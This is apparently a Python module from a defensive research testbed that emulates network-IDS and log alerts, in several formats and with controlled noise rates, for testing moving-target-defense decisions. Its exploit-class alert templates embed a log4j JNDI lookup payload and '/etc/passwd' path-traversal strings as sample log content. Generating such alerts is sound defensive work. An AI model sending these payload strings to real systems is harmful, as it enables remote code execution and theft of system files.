"""Defender-observable evidence feed (emulated network IDS + logs + CTI).

The live testbed exposes telemetry counters and controller state but no IDS.
To test whether *reading* security evidence improves MTD decisions, this module
emulates the alert feed a NIDS/log pipeline would produce for the attack that
is actually running, with controlled imperfections:

* ``detection_rate``      probability that the running attack raises alerts;
* ``confusion_rate``      probability that the alerts look like a confusable class;
* ``decoy_rate``          probability of benign-burst alerts on an unrelated node
                          (with an operations note explaining them);
* ``false_alert_rate``    probability of an unrelated spurious alert;
* ``style``               alert format: ``suricata`` / ``syslog`` (formats the
                          keyword baseline was written for and the classifier
                          is trained on) or a held-out format for
                          generalisation tests: ``zeek_json`` (Zeek logs),
                          ``cef`` (ArcSight CEF from a firewall/WAF),
                          ``ecs_json`` (Elastic Common Schema host/network
                          events) and ``netflow`` (IPFIX-style flow records
                          with no signature names at all).

The text never contains strategy IDs, Caldera ability names or the class label.
The ground-truth class is returned separately and is only used by the
evaluation (never placed in a prompt).  The emulation is declared in the paper
as an emulated sensor with stated detection/noise rates.
"""

from __future__ import annotations

import hashlib
import json
import random
from pathlib import Path
from typing import Any

PROJECT_ROOT = Path(__file__).resolve().parents[2]
DEFAULT_CTI_PATH = PROJECT_ROOT / "eval" / "configs" / "evidence" / "cti_advisories.json"

#: Address plan used in alert text (edge2_gw matches the testbed's 10.0.2.1).
NODE_ADDRESSES: dict[str, str] = {
    "sen1": "10.0.1.11", "sen2": "10.0.1.12", "sen3": "10.0.1.13",
    "sen4": "10.0.2.14", "sen5": "10.0.2.15", "sen6": "10.0.3.16",
    "sen7": "10.0.3.17", "sen8": "10.0.1.18", "sen9": "10.0.2.19", "sen10": "10.0.3.20",
    "edge1_gw": "10.0.1.1", "edge2_gw": "10.0.2.1", "edge3_gw": "10.0.3.1",
    "edge2_vm_s4": "10.0.2.24", "edge2_vm_s6": "10.0.2.26", "edge3_vm_s6": "10.0.3.26",
    "cloud_db": "10.0.10.5", "cloud_policy": "10.0.10.6", "cloud_logger": "10.0.10.7",
}
SUBNET_OF = {"1": "10.0.1.0/24", "2": "10.0.2.0/24", "3": "10.0.3.0/24", "10": "10.0.10.0/24"}

DEFAULT_EVIDENCE_CONFIG: dict[str, Any] = {
    "enabled": True,
    "style": "suricata",
    "detection_rate": 0.9,
    "confusion_rate": 0.1,
    "decoy_rate": 0.25,
    "false_alert_rate": 0.1,
    "ops_notes": True,
    "cti": True,
    "cti_path": str(DEFAULT_CTI_PATH),
}

CONFUSABLE = {
    "recon": "exploit",
    "traffic_pressure": "benign",
    "exploit": "recon",
    "pivot": "recon",
    "benign": "traffic_pressure",
}

TEMPLATES: dict[str, dict[str, list[str]]] = {
    "recon": {
        "suricata": [
            "[1:2010937:3] ET SCAN Suspicious inbound to multiple hosts {src_ip} -> {subnet} ({n} distinct destinations in 5s) [Priority: 2]",
            "[1:2001219:20] ET SCAN Potential SSH/HTTP sweep from {src_ip}: SYN to ports 22,80,8000 on {n} hosts [Priority: 2]",
            "[1:2100366:8] GPL ICMP_INFO PING sweep {src_ip} -> {subnet} [Priority: 3]",
        ],
        "syslog": [
            "edge-fw kernel: ARP who-has burst from {src} ({src_ip}) for {n} addresses in {subnet}",
            "{gw}: http 404 /health probes from {src_ip} against {n} sequential addresses",
            "ryu-mtd: stale-address hit: {src_ip} contacted retired VIP of {dst} ({n} attempts)",
        ],
        "zeek_json": [
            '{{"_path":"conn","id.orig_h":"{src_ip}","resp_h_unique":{n},"conn_state":"REJ","history":"S","service":"-","duration_s":4.8}}',
            '{{"_path":"weird","name":"many_resp_hosts","addl":"{src_ip} {n}","peer":"{gw}"}}',
        ],
    },
    "traffic_pressure": {
        "suricata": [
            "[1:2025883:2] ET DOS Excessive HTTP POST rate {src_ip} -> {dst_ip}:8000 ({rate} req/s) [Priority: 1]",
            "[1:2019011:3] ET POLICY HTTP request flood from single host {src_ip} ({rate} req/s, {pct}% HTTP 429) [Priority: 2]",
        ],
        "syslog": [
            "{gw}: telemetry queue depth {queue} (limit 64), {pct}% requests from {src} rejected with 429",
            "{dst}: worker backlog rising, {rate} req/s from {src_ip}, p95 latency {lat} ms",
        ],
        "zeek_json": [
            '{{"_path":"http","id.orig_h":"{src_ip}","id.resp_h":"{dst_ip}","method":"POST","uri":"/telemetry","trans_depth":{rate},"status_code":429,"resp_mime_types":["application/json"]}}',
            '{{"_path":"notice","note":"Rate::Threshold","msg":"{src_ip} sent {rate} requests/s to {dst_ip}","peer_descr":"{gw}"}}',
        ],
    },
    "exploit": {
        "suricata": [
            "[1:2034647:3] ET EXPLOIT Apache log4j RCE Attempt (jndi:ldap) {src_ip} -> {dst_ip}:8000 [Priority: 1]",
            "[1:2009362:5] ET WEB_SERVER /admin path traversal attempt {src_ip} -> {dst_ip} GET /admin/../../etc/passwd [Priority: 1]",
        ],
        "syslog": [
            "{dst}: java.lang.SecurityException: JNDI lookup blocked in header User-Agent from {src_ip}",
            "{dst}: auth failure for service account 'svc-ingest' from {src_ip}, followed by POST /admin/reload 200",
        ],
        "zeek_json": [
            '{{"_path":"http","id.orig_h":"{src_ip}","id.resp_h":"{dst_ip}","method":"GET","uri":"/admin/..%2f..%2fetc/passwd","status_code":403,"user_agent":"${{jndi:ldap://{src_ip}:1389/a}}"}}',
            '{{"_path":"notice","note":"HTTP::Unusual_Uri","msg":"payload-bearing header to {dst_ip}","sub":"svc-ingest"}}',
        ],
    },
    "pivot": {
        "suricata": [
            "[1:2027400:2] ET POLICY SSH session from edge worker {src_ip} to {dst_ip} (new internal route) [Priority: 2]",
        ],
        "syslog": [
            "{gw}: new east-west connection {src} -> {dst} not seen in baseline (tcp/22)",
        ],
        "zeek_json": [
            '{{"_path":"conn","id.orig_h":"{src_ip}","id.resp_h":"{dst_ip}","id.resp_p":22,"local_orig":true,"local_resp":true,"first_seen_pair":true}}',
        ],
    },
    "benign": {
        "suricata": [
            "[1:2019011:3] ET POLICY HTTP request burst from {src_ip} ({rate} req/s) [Priority: 3]",
        ],
        "syslog": [
            "{gw}: telemetry burst from {src} ({rate} msg/s), queue depth {queue}",
        ],
        "zeek_json": [
            '{{"_path":"notice","note":"Rate::Threshold","msg":"{src_ip} sent {rate} requests/s","peer_descr":"{gw}"}}',
        ],
    },
}

#: Held-out formats (never used to write the keyword list or train the classifier).
HELDOUT_TEMPLATES: dict[str, dict[str, list[str]]] = {'recon': {'cef': ['CEF:0|Fortinet|FortiGate|7.2.5|00013|anomaly: tcp_src_session|3|src={src_ip} dst={dst_ip} cnt={n} act=detected cs1=ip_dst_session cs1Label=AnomalyType', 'CEF:0|PaloAlto|PAN-OS|11.0|8001|host sweep|4|src={src_ip} dpt=8000 cnt={n} cs2={subnet} cs2Label=DestinationRange act=alert'], 'ecs_json': ['{{"event":{{"category":["network"],"type":["connection","denied"],"outcome":"failure"}},"source":{{"ip":"{src_ip}"}},"destination":{{"ip_count":{n}}},"network":{{"transport":"tcp"}},"flags":"S","observer":{{"name":"{gw}"}}}}', '{{"event":{{"category":["network"],"type":["protocol"]}},"source":{{"ip":"{src_ip}"}},"url":{{"path":"/health"}},"http":{{"response":{{"status_code":404}}}},"destination":{{"ip_count":{n}}}}}'], 'netflow': ['flow src={src_ip} dst_hosts={n} dport=22,80,8000 proto=6 pkts_out={n} pkts_in=0 bytes=2880 tcp_flags=S dur_ms=4800', 'flow src={src_ip} dst={subnet} proto=1 pkts_out={n} pkts_in=3 bytes=1932 icmp_type=8 dur_ms=5200']}, 'traffic_pressure': {'cef': ['CEF:0|Fortinet|FortiWeb|7.4|20000010|HTTP flood threshold exceeded|7|src={src_ip} dst={dst_ip} dpt=8000 requestMethod=POST cn1={rate} cn1Label=RequestsPerSecond act=monitor', 'CEF:0|F5|BIG-IP ASM|17.1|L7DoS|request rate anomaly|6|src={src_ip} dst={dst_ip} cn2={pct} cn2Label=Rejected429Percent'], 'ecs_json': ['{{"event":{{"category":["network"],"type":["protocol"]}},"source":{{"ip":"{src_ip}"}},"destination":{{"ip":"{dst_ip}","port":8000}},"http":{{"request":{{"method":"POST"}},"response":{{"status_code":429}}}},"metrics":{{"requests_per_second":{rate}}}}}', '{{"event":{{"category":["host"],"type":["info"]}},"host":{{"name":"{dst}"}},"system":{{"queue_depth":{queue},"p95_latency_ms":{lat}}},"source":{{"ip":"{src_ip}"}}}}'], 'netflow': ['flow src={src_ip} dst={dst_ip} dport=8000 proto=6 pkts_out={queue}0 pkts_in={queue} bytes={rate}000 pps={rate} dur_ms=1000 tcp_flags=PA', 'flow src={src_ip} dst={dst_ip} dport=8000 proto=6 flows_per_s={rate} avg_bytes_per_flow=412 resp_ratio=0.{pct}']}, 'exploit': {'cef': ['CEF:0|Fortinet|FortiWeb|7.4|50000001|Known Exploits|9|src={src_ip} dst={dst_ip} request=/admin/..%2f..%2fetc/passwd requestClientApplication=${{jndi:ldap://{src_ip}:1389/a}} act=blocked', 'CEF:0|Imperva|WAF|14.7|SIG-3341|Remote Code Execution|9|src={src_ip} dst={dst_ip} suser=svc-ingest requestMethod=POST request=/admin/reload outcome=200'], 'ecs_json': ['{{"event":{{"category":["intrusion_detection"],"type":["denied"]}},"source":{{"ip":"{src_ip}"}},"destination":{{"ip":"{dst_ip}"}},"url":{{"path":"/admin/../../etc/passwd"}},"user_agent":{{"original":"${{jndi:ldap://{src_ip}:1389/a}}"}}}}', '{{"event":{{"category":["authentication","process"],"type":["start"]}},"user":{{"name":"svc-ingest"}},"process":{{"name":"java","args":["-Dcom.sun.jndi.ldap.object.trustURLCodebase=true"]}},"host":{{"name":"{dst}"}},"source":{{"ip":"{src_ip}"}}}}'], 'netflow': ['flow src={src_ip} dst={dst_ip} dport=8000 proto=6 pkts_out=9 pkts_in=7 bytes_out=6120 bytes_in=980 dur_ms=310 tcp_flags=SPAF; then flow src={dst_ip} dst={src_ip} dport=1389 proto=6 bytes_out=144', 'flow src={src_ip} dst={dst_ip} dport=8000 proto=6 pkts_out=14 bytes_out=18400 avg_pkt_bytes=1314 dur_ms=220 tcp_flags=PA']}, 'pivot': {'cef': ['CEF:0|PaloAlto|PAN-OS|11.0|THREAT|internal ssh session|5|src={src_ip} dst={dst_ip} dpt=22 cs1=intrazone cs1Label=Zone cs3=first-seen cs3Label=PairHistory'], 'ecs_json': ['{{"event":{{"category":["network"],"type":["connection","start"]}},"source":{{"ip":"{src_ip}"}},"destination":{{"ip":"{dst_ip}","port":22}},"network":{{"direction":"internal"}},"process":{{"name":"ssh"}},"tags":["first_seen_pair"]}}'], 'netflow': ['flow src={src_ip} dst={dst_ip} dport=22 proto=6 pkts_out=41 pkts_in=38 bytes=9800 dur_ms=61000 tcp_flags=SPA direction=internal pair_seen_before=false']}, 'benign': {'cef': ['CEF:0|Fortinet|FortiGate|7.2.5|00020|traffic volume above baseline|2|src={src_ip} dst={gw} cn1={rate} cn1Label=MessagesPerSecond act=accept'], 'ecs_json': ['{{"event":{{"category":["network"],"type":["protocol"]}},"source":{{"ip":"{src_ip}"}},"destination":{{"ip":"{gw}"}},"http":{{"response":{{"status_code":202}}}},"metrics":{{"messages_per_second":{rate}}}}}'], 'netflow': ['flow src={src_ip} dst={gw} dport=8000 proto=6 pps={rate} resp_ratio=1.0 avg_bytes_per_flow=380 tcp_flags=PA']}}
for _cls, _styles in HELDOUT_TEMPLATES.items():
    TEMPLATES[_cls].update(_styles)

IN_DISTRIBUTION_STYLES = ("suricata", "syslog")
HELDOUT_STYLES = ("zeek_json", "cef", "ecs_json", "netflow")

OPS_NOTES = [
    "Change ticket CHG-{ticket}: firmware sync for {decoy} {window}; expect telemetry bursts from {decoy}.",
    "Ops: backup job on {decoy} scheduled {window}, transient upload spike expected.",
]


def _rng(seed: Any, stage_index: Any, salt: str) -> random.Random:
    digest = hashlib.sha256(f"{seed}|{stage_index}|{salt}".encode("utf-8")).hexdigest()
    return random.Random(int(digest[:16], 16))


def _address(node: str) -> str:
    return NODE_ADDRESSES.get(node, "10.0.99.99")


def _subnet(node: str) -> str:
    address = _address(node)
    third = address.split(".")[2] if address.count(".") == 3 else "99"
    return SUBNET_OF.get(third, f"10.0.{third}.0/24")


def _fill(template: str, *, rng: random.Random, src: str, dst: str, gw: str) -> str:
    return template.format(
        src=src, src_ip=_address(src), dst=dst, dst_ip=_address(dst), gw=gw,
        subnet=_subnet(dst or gw or src), n=rng.randint(12, 60), rate=rng.randint(40, 400),
        pct=rng.randint(10, 60), queue=rng.randint(40, 200), lat=rng.randint(80, 900),
    )


def attack_class_of_strategy(strategy: dict[str, Any] | None) -> str:
    if not strategy:
        return "benign"
    try:
        from game.game_model import attack_class_of

        return attack_class_of(strategy)
    except Exception:
        return str(strategy.get("attack_class") or "recon")


def load_cti(path: str | Path | None) -> list[dict[str, Any]]:
    try:
        payload = json.loads(Path(path or DEFAULT_CTI_PATH).read_text(encoding="utf-8"))
    except (OSError, json.JSONDecodeError, TypeError):
        return []
    return [item for item in payload.get("advisories") or [] if isinstance(item, dict)]


def _telemetry_signals(live_state: dict[str, Any]) -> dict[str, Any]:
    workload = dict(live_state.get("workload") or {})
    qos = dict(live_state.get("qos") or {})
    overhead = dict(live_state.get("overhead") or {})
    return {
        "gateway_received": workload.get("gateway_received"),
        "gateway_forwarded": workload.get("gateway_forwarded"),
        "gateway_dropped": workload.get("gateway_dropped"),
        "worker_requests": workload.get("worker_requests"),
        "cloud_storage_delta_ratio": workload.get("cloud_storage_delta_ratio"),
        "sensor_to_edge_latency_ms": qos.get("sensor_to_edge_latency_ms"),
        "edge_to_cloud_latency_ms": qos.get("edge_to_cloud_latency_ms"),
        "loss_rate": qos.get("loss_rate"),
        "controller_active_actions": overhead.get("controller_active_actions"),
        "active_mtd_meter_count": overhead.get("active_mtd_meter_count"),
    }


def build_defender_evidence(
    *,
    live_state: dict[str, Any],
    attacker_strategy: dict[str, Any] | None,
    attacker_dispatched: bool,
    seed: Any,
    stage_index: Any,
    config: dict[str, Any] | None = None,
    scenario_nodes: list[str] | None = None,
) -> dict[str, Any]:
    """Return ``{"evidence": <shown to defender>, "ground_truth": <eval only>, "digest": str}``."""
    cfg = {**DEFAULT_EVIDENCE_CONFIG, **(config or {})}
    rng = _rng(seed, stage_index, "evidence")
    truth = attack_class_of_strategy(attacker_strategy) if attacker_dispatched else "benign"
    path = [str(node) for node in (scenario_nodes or (attacker_strategy or {}).get("path") or []) if node]
    src = str((attacker_strategy or {}).get("entry_node") or (path[0] if path else live_state.get("entry_node") or "sen4"))
    dst = str((attacker_strategy or {}).get("target_asset") or (path[-1] if path else "edge2_gw"))
    gw = next((node for node in path if node.endswith("_gw")), "edge2_gw")
    style = str(cfg.get("style") or "suricata")
    if style not in TEMPLATES["recon"]:
        style = "suricata"

    alerts: list[dict[str, Any]] = []
    shown_class = truth
    detected = attacker_dispatched and rng.random() < float(cfg["detection_rate"])
    if attacker_dispatched and detected:
        if rng.random() < float(cfg["confusion_rate"]):
            shown_class = CONFUSABLE.get(truth, truth)
        templates = TEMPLATES.get(shown_class, TEMPLATES["recon"])[style]
        for template in rng.sample(templates, k=min(len(templates), rng.randint(1, 2))):
            alerts.append({"sensor": style, "text": _fill(template, rng=rng, src=src, dst=dst, gw=gw)})
    elif not attacker_dispatched:
        # Benign-burst episode: volume alerts that look like pressure.
        for template in TEMPLATES["benign"][style]:
            alerts.append({"sensor": style, "text": _fill(template, rng=rng, src=src, dst=dst, gw=gw)})

    ops_notes: list[str] = []
    decoy = ""
    if rng.random() < float(cfg["decoy_rate"]) or not attacker_dispatched:
        decoy = src if not attacker_dispatched else rng.choice([n for n in ("sen5", "sen9", "sen2") if n != src])
        decoy_template = rng.choice(TEMPLATES["benign"][style])
        alerts.append({"sensor": style, "text": _fill(decoy_template, rng=rng, src=decoy, dst=gw, gw=gw)})
        if cfg.get("ops_notes", True):
            ops_notes.append(rng.choice(OPS_NOTES).format(
                ticket=rng.randint(1000, 9999), decoy=decoy, window="during the current maintenance window",
            ))
    if rng.random() < float(cfg["false_alert_rate"]):
        spurious_class = rng.choice(["recon", "traffic_pressure", "exploit"])
        other = rng.choice(["sen1", "sen2", "sen8"])
        alerts.append({"sensor": style, "text": _fill(rng.choice(TEMPLATES[spurious_class][style]),
                                                       rng=rng, src=other, dst="edge1_gw", gw="edge1_gw")})
    rng.shuffle(alerts)

    advisories: list[dict[str, Any]] = []
    if cfg.get("cti", True):
        nodes = set(path) | {src, dst, gw}
        for advisory in load_cti(cfg.get("cti_path")):
            if str(advisory.get("affects") or "") in nodes:
                advisories.append({key: advisory.get(key) for key in ("id", "published", "affects", "text")})

    evidence = {
        "feed": "emulated_nids_and_service_logs",
        "alert_format": style,
        "alerts": [item["text"] for item in alerts],
        "ops_notes": ops_notes,
        "cti_advisories": advisories,
        "telemetry_signals": _telemetry_signals(live_state),
    }
    digest = hashlib.sha256(json.dumps(evidence, sort_keys=True).encode("utf-8")).hexdigest()[:16]
    return {
        "evidence": evidence,
        "ground_truth": {
            "attack_class": truth,
            "detected": bool(detected) if attacker_dispatched else None,
            "shown_class": shown_class if (detected or not attacker_dispatched) else "none",
            "decoy_node": decoy,
            "config": {key: cfg[key] for key in ("style", "detection_rate", "confusion_rate", "decoy_rate", "false_alert_rate")},
        },
        "digest": digest,
    }
